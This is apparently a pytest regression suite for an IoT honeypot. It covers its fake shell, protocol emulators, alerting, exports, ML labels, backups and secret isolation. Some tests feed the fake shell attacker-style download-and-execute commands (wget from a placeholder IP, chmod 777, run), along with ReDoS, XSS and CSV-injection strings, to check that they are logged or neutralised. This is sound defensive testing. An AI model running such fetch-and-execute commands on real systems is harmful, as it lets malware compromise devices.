"""
HoneyBot-IoT — regression tests for the v1.0 fixes (roadmap Days 1–3).

43 of the first 47 tests fail or hang on the v0.7 code (checked); the rest are safety checks.
Tests marked `needs_db` need PostgreSQL.
"""
import io
import os
import sys
import csv
import time
import uuid
import shutil
import asyncio
import tempfile
import subprocess

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
os.environ.setdefault("REDIS_URL", "redis://127.0.0.1:1/0")
os.environ.setdefault("CAPTURE_DIR", tempfile.mkdtemp(prefix="hb-captures-"))
os.environ.setdefault("DB_CONNECT_RETRIES", "1")

import pytest

from test_v07 import FakeSession

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))


def shell(device="smartlock", **kw):
    from common.fakeshell import FakeShell
    s = FakeSession(device=device)
    return s, FakeShell(device, session=s, **kw)


# ── fake shell ─────────────────────────────────────────────────────────────
def test_grep_cannot_freeze_the_honeypot():
    _, sh = shell()
    t = time.time()
    for pat in ("(a+)+$", "(a|a)*b", ".*.*.*.*.*.*b", "(.*a){20}", "a*a*a*a*a*a*a*b"):
        sh.run(f"echo {'a' * 400}c | grep '{pat}'")
    assert time.time() - t < 5


def test_grep_still_greps():
    _, sh = shell()
    assert "root" in sh.run("cat /etc/passwd | grep root")[0]
    assert sh.run("grep -c '^root' /etc/passwd")[0] == "1"
    assert "root" not in sh.run("grep -v root /etc/passwd")[0]
    assert "ARM" in sh.run("cat /proc/cpuinfo | grep -i 'model name'")[0]
    assert len(sh.run("grep 'root\\|admin' /etc/passwd")[0].splitlines()) == 2


def test_long_lines_are_fast():
    _, sh = shell()
    t = time.time()
    for line in ("> " * 4000, ">" * 8000, "echo " + "a>" * 4000, "|" * 8000, "sh -c " + "'" * 8000, ";" * 8000):
        sh.run(line)
    assert time.time() - t < 5


def test_pipe_inside_quotes():
    _, sh = shell()
    assert sh.run("echo 'a|b'")[0] == "a|b"
    assert sh.run('echo "x|y" | grep x')[0] == "x|y"


def test_sh_c_runs_the_whole_chain():
    s, sh = shell()
    sh.run('sh -c "cd /tmp; wget 198.51.100.9/a -O a; chmod 777 a; ./a"')
    assert [e["url"] for e in s.of("download_attempt")] == ["http://198.51.100.9/a"]
    assert [e["path"] for e in s.of("exec_attempt")] == ["/tmp/a"]
    assert sh.cwd == sh.home                   # a child shell does not move its parent


def test_sh_script_is_an_execution_and_runs():
    s, sh = shell()
    sh.run("cd /tmp; echo 'wget http://198.51.100.9/b.sh' > x.sh; echo 'id' >> x.sh")
    out, _ = sh.run("sh x.sh")
    assert "uid=0(root)" in out
    assert any(e["path"] == "/tmp/x.sh" for e in s.of("exec_attempt"))
    assert any(e["url"] == "http://198.51.100.9/b.sh" for e in s.of("download_attempt"))
    s2, sh2 = shell()
    sh2.run("cd /tmp; wget http://198.51.100.9/a.sh; sh a.sh")
    assert s2.of("exec_attempt")


def test_pipe_to_sh_is_an_execution():
    s, sh = shell()
    out, _ = sh.run("echo 'uname -m' | sh")
    assert out == "armv7l" and s.of("exec_attempt")


def test_script_recursion_is_bounded():
    _, sh = shell()
    sh.run("cd /tmp; echo 'sh x.sh; sh x.sh; sh x.sh' > x.sh")
    t = time.time()
    sh.run("sh x.sh")
    assert time.time() - t < 3


def test_printf_is_not_echo():
    _, sh = shell()
    assert sh.run(r"printf '\x41\x42%s' C")[0] == "ABC"
    sh.run(r"printf '\x7fELF\101' > /tmp/z")
    assert sh.files["/tmp/z"] == "\x7fELFA"


def test_exit_codes_recorded():
    class S(FakeSession):
        def command(self, cmd, output=None, **kw):
            self.commands.append((cmd, kw.get("exit_code")))
    from common.fakeshell import FakeShell
    s = S()
    sh = FakeShell("smartlock", session=s)
    for c in ("id", "nosuchcmd", "cat /nope | grep x", "false"):
        sh.run(c)
    assert [rc for _, rc in s.commands] == [0, 127, 1, 1]
    assert sh.run("nosuchcmd; echo $?")[0].endswith("127")


def test_redirects():
    _, sh = shell()
    sh.run("echo one > /tmp/a; echo two>>/tmp/a; echo err 2>/dev/null >/tmp/b")
    assert sh.files["/tmp/a"] == "one\ntwo\n" and sh.files["/tmp/b"] == "err\n"
    assert sh.run("echo quiet >/dev/null 2>&1")[0] == ""
    assert sh.run("echo 'a > b'")[0] == "a > b"


def test_shell_memory_quota():
    from common import fakeshell
    _, sh = shell()
    for _ in range(1200):
        sh.run("echo " + "A" * 8000 + " >> /tmp/big")
    assert len(sh.files["/tmp/big"]) <= fakeshell.MAX_FS_BYTES


def test_rm_captures_first():
    s, sh = shell()
    sh.run("echo -ne '\\x7fELF\\x01\\x01\\x01" + "A" * 80 + "' > /tmp/m")
    sh.run("rm -f /tmp/m")
    assert len(s.of("file_capture")) == 1


def test_ssh_channels_share_one_machine():
    from common.fakeshell import FakeShell
    s = FakeSession()
    m = FakeShell("smartlock", session=s)
    FakeShell("smartlock", session=s, parent=m).run("cd /tmp; wget http://198.51.100.9/q -O q")
    FakeShell("smartlock", session=s, parent=m).run("chmod +x /tmp/q")
    c = FakeShell("smartlock", session=s, parent=m)
    assert c.cwd == "/root"
    c.run("/tmp/q")
    assert s.of("exec_attempt")


# ── limits ─────────────────────────────────────────────────────────────────
def test_connection_limiter():
    from common.limits import ConnLimiter
    lim = ConnLimiter(max_total=3, max_per_ip=2)
    assert lim.acquire("a") and lim.acquire("a") and not lim.acquire("a")
    assert lim.acquire("b") and not lim.acquire("c")
    lim.release("a")
    assert lim.acquire("c")
    for ip in ("a", "b", "c"):
        lim.release(ip)
    assert lim.total == 0 and not lim._per_ip


def test_capture_quota(monkeypatch, tmp_path):
    from common import capture
    monkeypatch.setattr(capture, "CAPTURE_DIR", str(tmp_path))
    monkeypatch.setattr(capture, "MAX_TOTAL", 1500)
    monkeypatch.setattr(capture, "_usage", {"bytes": 0, "checked": 0.0})
    s = FakeSession()
    a = capture.store(s, b"\x7fELF" + b"A" * 1000, "http_upload", "a")
    b = capture.store(s, b"\x7fELF" + b"B" * 1000, "http_upload", "b")
    assert a["storage_path"] and b["storage_path"] is None and b["sha256"]


def _http(monkeypatch, app_name="cctv"):
    pytest.importorskip("httpx")
    from fastapi.testclient import TestClient
    from http_honeypot import http_honeypot as h
    s = FakeSession(protocol="HTTP", device=app_name)
    s.auth = lambda u, p, ok, **kw: s.events.append(("auth", dict(kw, username=u, password=p, success=ok)))
    monkeypatch.setattr(h.SESSIONS, "get", lambda *a, **k: s)
    return h, s, TestClient(getattr(h, app_name))


def test_http_body_limit(monkeypatch):
    h, s, c = _http(monkeypatch)
    monkeypatch.setattr(h, "MAX_BODY", 5000)
    assert c.post("/upgrade", content=b"A" * 6000).status_code == 413
    assert c.post("/upgrade", content=(b"A" * 1000 for _ in range(9))).status_code == 413     # chunked
    assert c.post("/upgrade", content=b"A" * 4000).status_code == 200
    ev = s.of("http_request")
    assert [e["oversize"] for e in ev] == [True, True, False]
    assert h._in_flight["bytes"] == 0


def test_http_login_still_works_and_headers_logged(monkeypatch):
    h, s, c = _http(monkeypatch)
    r = c.post("/login", data={"username": "admin", "password": "12345"}, follow_redirects=False)
    assert r.status_code == 302
    r = c.get("/cgi-bin/snapshot.cgi", headers={"Authorization": "Basic YWRtaW46MTIzNDU=", "Cookie": "k=v"})
    assert r.status_code == 200
    hdr = s.of("http_request")[-1]["headers"]
    assert hdr["authorization"].startswith("Basic") and hdr["cookie"]
    assert "V5.5.3" in r.headers["server"]            # FR-CC-04


def test_sensor_hmi_shows_real_history_and_escapes(monkeypatch):
    h, s, c = _http(monkeypatch, "sensor")
    from common.state import STATE
    STATE.sensor_config("t", {"mode": "<script>alert(1)</script>", "temp_threshold": "80"})
    STATE.tick()
    newest = STATE.history("sensor", 1)[0]
    page = c.get("/", auth=("admin", "admin")).text
    assert f"<td>{newest['temperature']}</td>" in page and newest["ts"][11:19] in page
    assert "<script>alert" not in page


def test_sensor_rejects_non_numeric_threshold():
    from common.state import DeviceState
    st = DeviceState()
    assert st.sensor_config("x", {"temp_threshold": "abc", "interval": "1e9"}) == {}
    assert st.sensor_config("x", {"temp_threshold": "21.5"}) == {"temp_threshold": "21.5"}


# ── MQTT / RTSP ────────────────────────────────────────────────────────────
class _Sock:
    def __init__(self):
        self.sent = b""

    def sendall(self, d):
        self.sent += d


def _mqtt(monkeypatch):
    from mqtt_honeypot import mqtt_honeypot as m

    class S(FakeSession):
        def set_device(self, d):
            self.device = d
    monkeypatch.setattr(m, "Session", lambda *a, **k: S(protocol="MQTT", device="sensor"))
    c = m.Client(_Sock(), ("203.0.113.5", 1))
    return m, c


def test_mqtt_lock_command_belongs_to_the_lock(monkeypatch):
    m, c = _mqtt(monkeypatch)
    c.on_publish(0, m.struct.pack("!H", 8) + b"lock/cmd" + b"unlock")
    assert c.s.device == "smartlock"
    assert c.s.of("mqtt_publish")[0]["device"] == "smartlock"
    assert c.s.of("state_change")[0]["device"] == "smartlock"
    c.on_publish(0, m.struct.pack("!H", 10) + b"camera/cmd" + b"off")
    assert c.s.of("state_change")[1]["device"] == "cctv"


def test_mqtt_retained_and_will(monkeypatch):
    m, c = _mqtt(monkeypatch)
    c.on_publish(1, m.struct.pack("!H", 3) + b"x/y" + b"hello")
    c.conn.sent = b""
    assert c.push_matching(["x/#"]) == 1 and b"hello" in c.conn.sent
    other = m.Client(_Sock(), ("203.0.113.6", 1))
    assert other.push_matching(["x/#"]) == 0           # never relayed to anyone else
    c.will = ("lock/cmd", "unlock")
    c.handle_message(*(c.will[0], c.will[1].encode(), 0, False), via="mqtt-will")
    assert c.s.of("mqtt_publish")[-1]["via"] == "mqtt-will"


def test_mqtt_interval_follows_the_device():
    from mqtt_honeypot import mqtt_honeypot as m
    from common.state import STATE, DEFAULTS
    assert DEFAULTS["sensor"]["interval"] == "30"      # FR-IS-01
    STATE.sensor_config("x", {"interval": "7"})
    assert m.telemetry_interval() == 7.0
    STATE.sensor_config("x", {"interval": "30"})


def _rtsp(monkeypatch):
    from rtsp_honeypot import rtsp_honeypot as r
    monkeypatch.setattr(r, "Session", lambda *a, **k: FakeSession(protocol="RTSP", device="cctv"))

    class W:
        def __init__(self):
            self.out = b""

        def get_extra_info(self, _):
            return ("203.0.113.7", 5)

        def write(self, d):
            self.out += d

        async def drain(self):
            pass
    w = W()
    c = r.RTSPConn(None, w)
    c.authed = True

    def call(method, path="/live", headers=None):
        w.out = b""
        asyncio.run(c.dispatch(method, "rtsp://h" + path, path, headers or {}, b"", "1"))
        return int(w.out.split()[1])
    return c, call


def test_rtsp_needs_setup_and_session(monkeypatch):
    c, call = _rtsp(monkeypatch)
    assert call("PLAY") == 455
    assert call("SETUP") == 461                                   # UDP: blocked by isolation
    assert call("SETUP", headers={"transport": "RTP/AVP/TCP;unicast;interleaved=0-1"}) == 200
    assert call("PLAY", headers={"session": "1"}) == 454
    assert call("PLAY", headers={"session": c.rtsp_session + ";timeout=60"}) == 200
    assert call("TEARDOWN", headers={"session": c.rtsp_session}) == 200


def test_rtsp_route_probe_logged_before_login(monkeypatch):
    c, call = _rtsp(monkeypatch)
    c.authed = False
    assert call("DESCRIBE", "/no/such/path") == 401
    assert c.s.of("rtsp_route_probe")


# ── campaigns ──────────────────────────────────────────────────────────────
def _chain():
    L = "abcdefghijklmnop"
    return {f"10.0.0.{i}": set(L[i:i + 5]) for i in range(10)}


def test_campaign_members_really_share_credentials():
    from intel.correlate import cluster, core_credentials
    for g in cluster(_chain()):
        assert core_credentials(g, _chain())
    same = {f"10.1.0.{i}": {"a", "b", "c", "d", "e"} for i in range(4)}
    assert cluster({**same, "10.9.9.9": {"v", "w", "x", "y", "z"}}) == [sorted(same)]


def test_campaign_clustering_is_fast():
    import random
    from intel.correlate import cluster
    rnd = random.Random(1)
    pool = [f"u{i}:p{i}" for i in range(60)]
    sets = {f"10.{i // 250}.{i % 250}.1": set(rnd.sample(pool, 20)) for i in range(2000)}
    t = time.time()
    cluster(sets)
    assert time.time() - t < 4


def test_campaign_id_is_stable(monkeypatch):
    from intel import correlate
    db, sets = {}, {f"10.2.0.{i}": ["a", "b", "c", "d", "e"] for i in range(2)}

    def fetchall(q, p=()):
        return [(c, v) for c, v in db.items()] if "FROM campaigns" in q else list(sets.items())

    def execute(q, p=()):
        if "INSERT INTO campaigns" in q:
            db[p[0]] = p[2]
    monkeypatch.setattr(correlate, "fetchall", fetchall)
    monkeypatch.setattr(correlate, "execute", execute)
    correlate.update_campaigns()
    first = list(db)
    sets["10.2.0.9"] = ["a", "b", "c", "d", "f", "e"]
    correlate.update_campaigns()
    assert list(db) == first and len(db[first[0]]) == 3


# ── exports ────────────────────────────────────────────────────────────────
def test_csv_formula_injection():
    pytest.importorskip("fastapi")
    from api.api import csv_safe
    assert csv_safe("=HYPERLINK(1)") == "'=HYPERLINK(1)" and csv_safe("@x")[0] == "'"
    assert csv_safe("admin") == "admin" and csv_safe(5) == 5 and csv_safe(None) is None


def test_pdf_survives_markup_in_attacker_text():
    pytest.importorskip("reportlab")
    from intel.report import render_pdf
    evil = "</b><font color=red <a href='x'>&"
    r = {"window_hours": 24, "generated_at": "now", "summary": evil,
         "totals": {k: 0 for k in ("events", "sessions", "unique_ips", "auth_attempts", "successful_logins",
                                   "commands", "downloads", "detections", "alerts_sent", "iocs", "samples",
                                   "new_iocs", "campaigns")},
         "detections_by_severity": {s: 0 for s in ("CRITICAL", "HIGH", "MEDIUM", "LOW")},
         "events_by_protocol": {p: 1 for p in ("SSH", "Telnet", "HTTP", "MQTT", "RTSP")},
         "detections_by_type": [], "top_attackers": [], "mitre": [], "samples": [], "campaigns": [],
         "top_credentials": [{"username": evil, "password": evil, "count": 1, "worked": False}],
         "new_iocs": [{"type": "url", "value": evil, "hits": 1, "source_ip": "1.1.1.1"}]}
    assert render_pdf(r)[:4] == b"%PDF"


# ── ML labels ──────────────────────────────────────────────────────────────
def test_every_detection_type_has_a_class():
    from intel.mitre import TECHNIQUES_BY_TYPE
    from ml.features import TYPE_TO_CLASS, weak_label
    assert set(TECHNIQUES_BY_TYPE) - {"ML_ANOMALY"} == set(TYPE_TO_CLASS)     # ML_ANOMALY is not a rule label
    assert all(weak_label([t]) != "normal" for t in TECHNIQUES_BY_TYPE if t != "ML_ANOMALY")


def test_ground_truth_and_kappa():
    from ml.ground_truth import label_sessions, agreement, _ts
    runs = [{"class": "brute_force", "ips": ["1.1.1.1"], "start": _ts("2026-11-25T10:00:00Z"), "end": _ts("2026-11-25T10:01:00Z")},
            {"class": "normal", "ips": ["1.1.1.1"], "start": _ts("2026-11-25T10:05:00Z"), "end": _ts("2026-11-25T10:06:00Z")}]
    ev = [("s1", "1.1.1.1", "2026-11-25T10:00:30Z"), ("s1", "1.1.1.1", "2026-11-25T10:00:40Z"),
          ("s1", "1.1.1.1", "2026-11-25T10:05:30Z"),             # majority wins
          ("s2", "1.1.1.1", "2026-11-25T10:05:30Z"), ("s3", "9.9.9.9", "2026-11-25T10:00:30Z"),
          ("s4", "1.1.1.1", "2026-11-25T10:00:30Z"), ("s4", "1.1.1.1", "2026-11-25T10:05:30Z")]   # tie: no label
    assert label_sessions(runs, ev) == {"s1": "brute_force", "s2": "normal"}
    po, kappa, n = agreement({"a": "normal", "b": "port_scan"}, {"a": "normal", "b": "port_scan", "c": "normal"})
    assert (po, kappa, n) == (1.0, 1.0, 2)


def test_simulator_scenarios_all_have_a_class():
    import simulate_attacks as sim
    from ml.ground_truth import CLASSES
    RULE_ONLY = {"dos"}          # detected by the rate-based DoS rules, not an ML class
    assert set(sim.SCENARIO_CLASS) | RULE_ONLY == set(sim.SCENARIOS)   # every scenario is ML-classified or rule-only
    assert set(sim.SCENARIO_CLASS.values()) == set(CLASSES)            # ML scenarios still cover exactly the six classes


# ── outage spool ───────────────────────────────────────────────────────────
@pytest.fixture
def spool(monkeypatch, tmp_path):
    from common import db
    monkeypatch.setattr(db, "SPOOL_DIR", str(tmp_path))
    monkeypatch.setattr(db.time, "sleep", lambda s: None)
    written, state = [], {"up": False}

    def flush(batch):
        if not state["up"]:
            raise RuntimeError("database down")
        written.extend(batch)
    monkeypatch.setattr(db, "_flush", flush)
    state["up"] = True
    db.flush(10)                       # rows queued by earlier tests
    db._replay()
    state["up"] = False
    written.clear()
    return db, written, state


def test_outage_keeps_every_row_in_order(spool):
    db, written, state = spool
    db._persist([("session", "S", ["1", db._now()])])
    db._persist([("event", "E", ["1", {"a": 1}])])
    assert not written and db._spooled()
    state["up"] = True
    db._persist([("event", "E", ["2"])])
    assert [(w[0], w[2][0]) for w in written] == [("session", "1"), ("event", "1"), ("event", "2")]
    assert not db._spooled()


def test_replay_failure_keeps_the_rest(spool):
    db, written, state = spool
    db._persist([("event", "E", [str(i)]) for i in range(450)])
    state["up"] = True
    real, calls = db._flush, []

    def flaky(batch):
        calls.append(1)
        if len(calls) == 2:
            raise RuntimeError("down again")
        real(batch)
    db._flush = flaky
    with pytest.raises(RuntimeError):
        db._replay()
    assert len(written) == 200
    db._flush = real
    db._replay()
    assert [w[2][0] for w in written] == [str(i) for i in range(450)]


def test_queries_survive_an_unreachable_database(monkeypatch):
    """/api/health must answer db:false, not crash with a 500."""
    from common import db

    class Pool:
        def getconn(self):
            raise db.psycopg2.OperationalError("connection refused")
    monkeypatch.setattr(db, "get_pool", lambda: Pool())
    assert db.fetchall("SELECT 1") == [] and db.fetchdicts("SELECT 1") == [] and db.execute("SELECT 1") is None
    assert db.scalar("SELECT 1", default=7) == 7


# ── backup script ──────────────────────────────────────────────────────────
SH = shutil.which("sh")


def _posix(p):
    p = str(p).replace("\\", "/")
    return f"/{p[0].lower()}{p[2:]}" if len(p) > 1 and p[1] == ":" else p


def _backup(tmp_path, cmd, pg_ok=True, keep=2, extra=None):
    d = tmp_path / "bin"
    d.mkdir(exist_ok=True)
    pg = d / "pg_dump"
    body = 'while [ $# -gt 0 ]; do [ "$1" = "-f" ] && echo dump > "$2"; shift; done\n' if pg_ok else "exit 1\n"
    pg.write_bytes(("#!/bin/sh\n" + body).encode())
    os.chmod(pg, 0o755)
    for n in ("out", "cap"):
        (tmp_path / n).mkdir(exist_ok=True)
    env = dict(os.environ, POSTGRES_PASSWORD="x", BACKUP_DIR=_posix(tmp_path / "out"),
               BACKUP_SAMPLES_DIR=_posix(tmp_path / "cap"), BACKUP_PCAP_DIR=_posix(tmp_path / "pcap"),
               BACKUP_KEEP=str(keep), BACKUP_START_DELAY="0", BACKUP_LOOP_ONCE="1", **(extra or {}))
    script = f'export PATH="{_posix(d)}:$PATH"; exec sh "{_posix(ROOT)}/deploy/backup.sh" {cmd}'
    return subprocess.run([SH, "-c", script], env=env, capture_output=True, text=True, timeout=60)


def _old_sets(tmp_path, n=3):
    out = tmp_path / "out"
    out.mkdir(exist_ok=True)
    for i in range(1, n + 1):
        for f in (f"honeybot-db-2026010{i}-000000.dump", f"honeybot-samples-2026010{i}-000000.tar.gz",
                  f"honeybot-2026010{i}-000000.sha256"):
            (out / f).write_text("old")
    return out


@pytest.mark.skipif(not SH, reason="no POSIX shell")
def test_failed_dump_is_reported_and_prunes_nothing(tmp_path):
    out = _old_sets(tmp_path)
    before = sorted(p.name for p in out.iterdir())
    r = _backup(tmp_path, "loop", pg_ok=False)
    assert "backup FAILED" in r.stdout and "written" not in r.stdout
    assert sorted(p.name for p in out.iterdir()) == before
    assert _backup(tmp_path, "once", pg_ok=False).returncode != 0


@pytest.mark.skipif(not SH, reason="no POSIX shell")
def test_good_backup_is_written_verified_and_pruned(tmp_path):
    out = _old_sets(tmp_path)
    r = _backup(tmp_path, "once")
    assert r.returncode == 0, r.stdout + r.stderr
    assert "written" in r.stdout and len(list(out.glob("*.sha256"))) == 2
    assert _backup(tmp_path, "verify").returncode == 0
    newest = sorted(out.glob("honeybot-db-*.dump"))[-1]
    newest.write_text("tampered")
    assert _backup(tmp_path, "verify").returncode != 0


@pytest.mark.skipif(not SH, reason="no POSIX shell")
def test_set_without_dump_is_not_valid(tmp_path):
    out = tmp_path / "out"
    out.mkdir()
    (out / "honeybot-samples-20260101-000000.tar.gz").write_text("x")
    import hashlib
    h = hashlib.sha256(b"x").hexdigest()
    (out / "honeybot-20260101-000000.sha256").write_text(f"{h}  honeybot-samples-20260101-000000.tar.gz\n")
    assert _backup(tmp_path, "verify").returncode != 0


# ── secrets ────────────────────────────────────────────────────────────────
def test_honeypots_get_no_secrets():
    yaml = pytest.importorskip("yaml")
    with open(os.path.join(ROOT, "docker-compose.yml"), encoding="utf-8") as f:
        c = yaml.safe_load(f)
    for name, svc in c["services"].items():
        assert "env_file" not in svc, name
        env = svc.get("environment") or {}
        if name.endswith("_honeypot") or name == "device_state":
            assert "honeybot_ingest" in env["DATABASE_URL"], name
            bad = [k for k in env if any(x in k for x in ("PASSWORD", "TOKEN", "SMTP", "DASHBOARD"))]
            assert not bad, (name, bad)
        if "SLACK_WEBHOOK_URL" in env or "SMTP_PASSWORD" in env:
            assert name == "intel"


def test_make_env_generates_fresh_passwords(tmp_path):
    for d in ("deploy",):
        (tmp_path / d).mkdir()
    shutil.copy(os.path.join(ROOT, "deploy", "make-env.py"), tmp_path / "deploy" / "make-env.py")
    shutil.copy(os.path.join(ROOT, ".env.example"), tmp_path / ".env.example")
    (tmp_path / "old.env").write_text("POSTGRES_PASSWORD=weak\nDASHBOARD_PASSWORD=mine\n")
    r = subprocess.run([sys.executable, str(tmp_path / "deploy" / "make-env.py"), "--from", str(tmp_path / "old.env")],
                       capture_output=True, text=True)
    env = dict(line.split("=", 1) for line in (tmp_path / ".env").read_text().splitlines()
               if "=" in line and not line.startswith("#"))
    assert env["DASHBOARD_PASSWORD"] == "mine" and len(env["POSTGRES_PASSWORD"]) == 40
    assert len({env[k] for k in ("POSTGRES_PASSWORD", "DB_APP_PASSWORD", "DB_INGEST_PASSWORD")}) == 3
    assert env["POSTGRES_PASSWORD"] not in r.stdout and "__RANDOM__" not in (tmp_path / ".env").read_text()


# ═══════════════════════════════════════════════════════════════════════════
#  Integration (PostgreSQL required)
# ═══════════════════════════════════════════════════════════════════════════
from test_v07 import needs_db                                              # noqa: E402


def _det(ip, sev, typ="BRUTE_FORCE", **kw):
    return dict(ip=ip, attack_type=typ, severity=sev, details=f"{sev} test", protocol="SSH",
                device="smartlock", session_id=None, **kw)


@pytest.fixture
def ip():
    return f"198.19.{uuid.uuid4().int % 250}.{uuid.uuid4().int % 250}"


@needs_db
def test_rising_severity_alerts(ip, monkeypatch):
    from intel import engine
    from alerts import notifier
    from common.db import fetchall
    monkeypatch.setattr(notifier, "send_slack", lambda t: ("sent", None))
    monkeypatch.setattr(notifier, "send_email", lambda *a, **k: ("sent", None))
    assert notifier.notify(engine.store([_det(ip, "MEDIUM")])) == 0      # below the threshold
    up = engine.store([_det(ip, "CRITICAL")])
    assert len(up) == 1 and up[0]["escalated"]
    assert notifier.notify(up) == 1                                       # v0.7: never alerted
    assert engine.store([_det(ip, "CRITICAL")]) == []
    assert fetchall("SELECT COUNT(*), max(severity) FROM detections WHERE ip=%s", (ip,)) == [(1, "CRITICAL")]
    assert fetchall("SELECT COUNT(*) FROM alerts WHERE ip=%s AND channel='email' AND status='sent'", (ip,)) == [(1,)]


@needs_db
def test_no_duplicate_when_the_clock_hour_changes(ip):
    from intel import engine
    from common.db import fetchall, execute
    engine.store([_det(ip, "HIGH")])
    execute("UPDATE detections SET timestamp = NOW() - INTERVAL '70 minutes', last_seen = NOW() - INTERVAL '5 minutes' "
            "WHERE ip=%s", (ip,))
    assert engine.store([_det(ip, "HIGH")]) == []                # still the same attack
    execute("UPDATE detections SET last_seen = NOW() - INTERVAL '61 minutes' WHERE ip=%s", (ip,))
    assert len(engine.store([_det(ip, "HIGH")])) == 1            # a new attack after a quiet hour
    assert fetchall("SELECT COUNT(*) FROM detections WHERE ip=%s", (ip,)) == [(2,)]


@needs_db
def test_failed_alert_does_not_suppress_the_next(ip, monkeypatch):
    from intel import engine
    from alerts import notifier
    monkeypatch.setattr(notifier, "send_slack", lambda t: ("failed", "no route"))
    monkeypatch.setattr(notifier, "send_email", lambda *a, **k: ("failed", "no route"))
    notifier.notify(engine.store([_det(ip, "CRITICAL")]))
    monkeypatch.setattr(notifier, "send_slack", lambda t: ("sent", None))
    assert notifier.notify(engine.store([_det(ip, "HIGH", "MALWARE_DELIVERY")])) == 1


@needs_db
def test_detect_now_never_runs_in_the_api(monkeypatch):
    pytest.importorskip("httpx")
    from fastapi.testclient import TestClient
    from api import api
    from intel import engine
    monkeypatch.setattr(engine, "run_once", lambda: pytest.fail("ran inside the API"))

    class R:
        q = []

        def rpush(self, k, v): self.q.append((k, v))
        def expire(self, *a): pass
        def blpop(self, keys, timeout=0):
            return (keys[0], '{"new_detections": 3, "samples_scanned": 1}')
    monkeypatch.setattr(api, "redis_client", lambda: R())
    out = TestClient(api.app).post("/api/detect").json()
    assert out["status"] == "ok" and out["new_detections"] == 3 and R.q[0][0] == engine.REQ_QUEUE


@needs_db
def test_daily_report_retries_after_smtp_failure(monkeypatch):
    from datetime import datetime, timezone
    from intel import report
    from alerts import notifier
    from common.db import execute
    execute("DELETE FROM intel_state WHERE key LIKE 'last_daily_report%%'")
    sent = []
    monkeypatch.setattr(notifier, "email_configured", lambda: True)
    monkeypatch.setattr(report, "render_pdf", lambda r: b"%PDF")
    monkeypatch.setattr(notifier, "send_email", lambda *a, **k: (sent.append(1), ("failed", "x"))[1])
    day = lambda h: datetime(2026, 11, 25, h, 5, tzinfo=timezone.utc)      # a Wednesday
    report.maybe_send_daily(day(10)); report.maybe_send_daily(day(10))
    assert len(sent) == 1                                          # not again within the hour
    monkeypatch.setattr(notifier, "send_email", lambda *a, **k: (sent.append(1), ("sent", None))[1])
    report.maybe_send_daily(day(11)); report.maybe_send_daily(day(12))
    assert len(sent) == 2                                          # retried once, then done
    execute("DELETE FROM intel_state WHERE key LIKE 'last_daily_report%%'")


@needs_db
def test_mqtt_events_are_stored_under_the_right_device(ip):
    from common.db import Session, flush, fetchall
    s = Session("MQTT", "sensor", ip, 1, 1883)
    s.set_device("smartlock")
    s.event("state_change", device="smartlock", payload="lock_state=unlocked")
    s.close()
    flush(10)
    assert fetchall("SELECT device FROM sessions WHERE ip=%s", (ip,)) == [("smartlock",)]
    assert fetchall("SELECT device FROM events WHERE ip=%s AND event_type='state_change'", (ip,)) == [("smartlock",)]


@needs_db
def test_dataset_has_the_new_features(ip):
    from common.db import Session, flush
    from common.fakeshell import FakeShell
    from ml.features import build_dataset, to_csv
    s = Session("SSH", "smartlock", ip, 1, 2222)
    s.auth("root", "root", True)
    sh = FakeShell("smartlock", session=s)
    sh.run("echo -ne '\\x7f\\x45' > /tmp/a; nosuch")
    sh.run("nosuchcmd")
    s.close()
    flush(10)
    row = next(r for r in build_dataset(1) if r["ip"] == ip)
    assert row["cmd_hex_escapes"] == 1 and row["cmd_not_found"] >= 1 and row["cmd_entropy"] > 2
    assert "cmd_text" not in row and row["duration_s"] >= 0
    head = next(csv.reader(io.StringIO(to_csv(build_dataset(1)))))
    assert head[-2:] == ["attack_types", "label"]


# ── camera: four channels with their own video (web live view and RTSP) ─────────
def test_camera_web_live_view_has_four_channel_videos(monkeypatch):
    h, s, c = _http(monkeypatch)
    basic = {"Authorization": "Basic YWRtaW46MTIzNDU="}
    assert c.get("/video/ch2.mp4").status_code == 401                 # needs the login
    sizes = set()
    for ch in (1, 2, 3, 4):
        r = c.get(f"/video/ch{ch}.mp4", headers=basic)
        assert r.status_code == 200 and r.headers["content-type"] == "video/mp4"
        assert r.content[4:8] == b"ftyp"
        sizes.add(len(r.content))
    assert len(sizes) == 4                                            # four different clips
    assert [e["channel"] for e in s.of("stream_access")] == [1, 2, 3, 4]
    assert c.get("/video/ch5.mp4", headers=basic).status_code == 404
    r = c.get("/video/ch3.mp4", headers={**basic, "Range": "bytes=0-99"})
    assert r.status_code == 206 and len(r.content) == 100


def test_rtsp_streams_the_channel_in_the_url():
    from rtsp_honeypot import rtsp_honeypot as r, video
    assert r.camera_channel("rtsp://h/cam/realmonitor?channel=3&subtype=0") == 3
    assert r.camera_channel("rtsp://h/Streaming/Channels/201") == 2
    assert r.camera_channel("rtsp://h/ch4") == 4
    assert r.camera_channel("rtsp://h/live") == 1
    assert r.camera_channel("rtsp://h/cam/realmonitor?channel=9") == 1
    clips = [video.clip(ch) for ch in (1, 2, 3, 4)]
    assert all(len(c.frames) == 120 for c in clips)
    assert len({c.frames[5][0] for c in clips}) == 4                  # really different video
    assert video.clip(9) is clips[0]
